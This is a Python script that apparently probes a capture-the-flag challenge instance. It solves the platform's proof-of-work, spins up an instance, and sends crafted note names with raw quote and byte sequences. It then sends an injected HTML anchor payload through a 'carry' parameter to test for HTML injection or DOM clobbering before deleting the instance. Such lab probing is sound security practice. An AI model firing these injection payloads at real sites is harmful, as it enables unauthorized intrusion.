#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import json
import re
import ssl
import struct
import time
import urllib.error
import urllib.parse
import urllib.request
import http.cookiejar
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = "https://nhnc-whale.whale-tw.com"
CHALLENGE = "xdd"
CTX = ssl.create_default_context()
COOKIE_JAR = http.cookiejar.CookieJar()
API_OPENER = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(COOKIE_JAR),
    urllib.request.HTTPSHandler(context=CTX),
)


def public_headers(headers: dict) -> dict:
    out = {}
    for key, value in headers.items():
        if key.lower() in {"set-cookie", "cookie"}:
            out[key] = "<redacted>"
        else:
            out[key] = value
    return out


def api(path: str, method: str = "GET", obj: dict | None = None, timeout: int = 20) -> tuple[int, dict, str]:
    data = None
    headers = {"User-Agent": "codex08-remote-instance-probe"}
    if obj is not None:
        data = json.dumps(obj).encode()
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(BASE + path, data=data, headers=headers, method=method)
    try:
        with API_OPENER.open(req, timeout=timeout) as res:
            body = res.read(2_000_000).decode("utf-8", "replace")
            return res.status, dict(res.headers), body
    except urllib.error.HTTPError as e:
        body = e.read(2_000_000).decode("utf-8", "replace")
        return e.code, dict(e.headers), body


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http(url: str, data: bytes | None = None, headers: dict[str, str] | None = None) -> tuple[int, dict, bytes]:
    opener = urllib.request.build_opener(NoRedirect, urllib.request.HTTPSHandler(context=CTX))
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with opener.open(req, timeout=15) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(1_000_000)


def has_leading_zero_bits(digest: bytes, bits: int) -> bool:
    full = bits // 8
    if any(digest[i] != 0 for i in range(full)):
        return False
    rest = bits % 8
    if rest == 0:
        return True
    return (digest[full] >> (8 - rest)) == 0


def solve_pow(token: str, bits: int) -> dict:
    nonce = 0
    start = time.time()
    while True:
        digest = hashlib.sha256(f"{token}:{nonce}".encode()).digest()
        if has_leading_zero_bits(digest, bits):
            return {
                "token": token,
                "nonce": str(nonce),
                "attempts": nonce + 1,
                "seconds": time.time() - start,
                "digest_hex": digest.hex(),
            }
        nonce += 1


def extract_instance_urls(instance: dict) -> dict:
    urls = {}
    for key, value in instance.items():
        if isinstance(value, str) and value.startswith(("http://", "https://")):
            urls[key] = value
    for key in ["ports", "urls", "services", "connections"]:
        value = instance.get(key)
        if isinstance(value, list):
            for item in value:
                if isinstance(item, dict):
                    label = item.get("name") or item.get("label") or item.get("port") or f"{key}{len(urls)}"
                    for vk, vv in item.items():
                        if isinstance(vv, str) and vv.startswith(("http://", "https://")):
                            urls[str(label)] = vv
                        elif vk == "value" and isinstance(vv, str) and vv.startswith(("http://", "https://")):
                            urls[str(label)] = vv
    return urls


def create_note(web_url: str, name: bytes, memo: bytes, slot: str) -> str | None:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=" + urllib.parse.quote_from_bytes(memo).encode(),
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, _ = http(web_url.rstrip("/") + "/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status == 303 and "id=" in loc:
        return urllib.parse.urljoin(web_url, loc)
    return None


def probe_web(web_url: str) -> dict:
    root_status, root_headers, root_body = http(web_url.rstrip("/") + "/")
    root_text = root_body.decode("utf-8", "replace")
    normal = create_note(web_url, b"codex17 remote normal", b"memo", "codex17-normal")
    normal_view = {}
    if normal:
        s, h, b = http(normal)
        text = b.decode("utf-8", "replace")
        normal_view = {
            "url": normal,
            "status": s,
            "csp": h.get("Content-Security-Policy", ""),
            "script_count": len(re.findall(r"<script\\b", text, re.I)),
            "title": re.findall(r"<title>(.*?)</title>", text, re.I | re.S)[:3],
        }
    raw_name = b"''''" + struct.pack("<H", 0x1800)
    raw = create_note(web_url, raw_name, b"", "codex17-carry")
    raw_view = {}
    if raw:
        payload = '<a id="codex17Remote" name="codex17Remote" href="/drop.php?slot=codex17">x</a>'
        url = raw + "&" + urllib.parse.urlencode({"carry": payload})
        s, h, b = http(url)
        text = b.decode("utf-8", "replace")
        raw_view = {
            "url": url,
            "status": s,
            "csp": h.get("Content-Security-Policy", ""),
            "literal_anchor": '<a id="codex17Remote"' in text,
            "script_count": len(re.findall(r"<script\\b", text, re.I)),
            "body_window": text[text.find("codex17Remote") - 180 : text.find("codex17Remote") + 400] if "codex17Remote" in text else text[:700],
        }
    return {
        "root_status": root_status,
        "root_title": re.findall(r"<title>(.*?)</title>", root_text, re.I | re.S)[:3],
        "root_csp": root_headers.get("Content-Security-Policy", ""),
        "root_script_count": len(re.findall(r"<script\\b", root_text, re.I)),
        "normal_view": normal_view,
        "raw_carry_view": raw_view,
    }


def main() -> int:
    report: dict = {"challenge": CHALLENGE, "steps": []}
    urls = {}
    rc = 0
    try:
        status, headers, body = api("/api/pow", "POST", {"challenge": CHALLENGE})
        report["pow_response"] = {"status": status, "headers": public_headers(headers), "body": body[:1000]}
        if status != 200:
            rc = 1
            return rc
        challenge = json.loads(body)
        pow_solution = solve_pow(challenge["token"], int(challenge["difficulty_bits"]))
        report["pow_solution"] = {
            k: pow_solution[k]
            for k in ["nonce", "attempts", "seconds", "digest_hex"]
        }
        report["api_cookie_count"] = len(COOKIE_JAR)
        status, headers, body = api(
            "/api/instances",
            "POST",
            {"challenge": CHALLENGE, "pow": {"token": pow_solution["token"], "nonce": pow_solution["nonce"]}},
            timeout=180,
        )
        report["start_response"] = {"status": status, "headers": public_headers(headers), "body": body[:2000]}
        time.sleep(1.0)
        status_i, _h_i, body_i = api("/api/instances")
        report["instances_response"] = {"status": status_i, "body": body_i[:4000]}
        instances = json.loads(body_i).get("instances", []) if status_i == 200 else []
        xdd_instances = [i for i in instances if i.get("challenge") == CHALLENGE or i.get("challenge_id") == CHALLENGE or i.get("name") == CHALLENGE]
        target = xdd_instances[0] if xdd_instances else (instances[0] if instances else {})
        report["target_instance"] = target
        urls = extract_instance_urls(target)
        report["extracted_urls"] = urls
        web_url = urls.get("web") or urls.get("Web") or next((v for k, v in urls.items() if "review" not in str(k).lower()), "")
        if web_url:
            report["web_probe"] = probe_web(web_url)
        instance_id = target.get("id") or target.get("instance_id")
        if instance_id:
            d_status, d_headers, d_body = api("/api/instances/" + urllib.parse.quote(str(instance_id)), "DELETE")
            report["delete_response"] = {"status": d_status, "body": d_body[:1000]}
        else:
            report["delete_response"] = {"status": None, "body": "no instance id found"}
    except Exception as exc:
        report["exception"] = {"type": type(exc).__name__, "message": str(exc)}
        try:
            status_i, _h_i, body_i = api("/api/instances", timeout=10)
            report["instances_after_exception"] = {"status": status_i, "body": body_i[:4000]}
        except Exception as exc2:
            report["instances_after_exception_error"] = {"type": type(exc2).__name__, "message": str(exc2)}
        rc = 1
    finally:
        (ROOT / "17_remote_instance_surface_probe.json").write_text(json.dumps(report, indent=2, sort_keys=True))
        lines = [
            "# remote instance surface probe",
            f"pow_status={report.get('pow_response', {}).get('status')}",
            f"pow_nonce={report.get('pow_solution', {}).get('nonce')}",
            f"pow_attempts={report.get('pow_solution', {}).get('attempts')}",
            f"cookie_count={report.get('api_cookie_count')}",
            f"start_status={report.get('start_response', {}).get('status')}",
            f"exception={report.get('exception')}",
            f"instances_status={report.get('instances_response', report.get('instances_after_exception', {})).get('status')}",
            f"urls={urls}",
            f"web_probe={json.dumps(report.get('web_probe', {}), sort_keys=True)[:1200]}",
            f"delete={report.get('delete_response')}",
        ]
        (ROOT / "17_remote_instance_surface_probe.out").write_text("\n".join(lines) + "\n")
        print("\n".join(lines))
    return rc


if __name__ == "__main__":
    raise SystemExit(main())
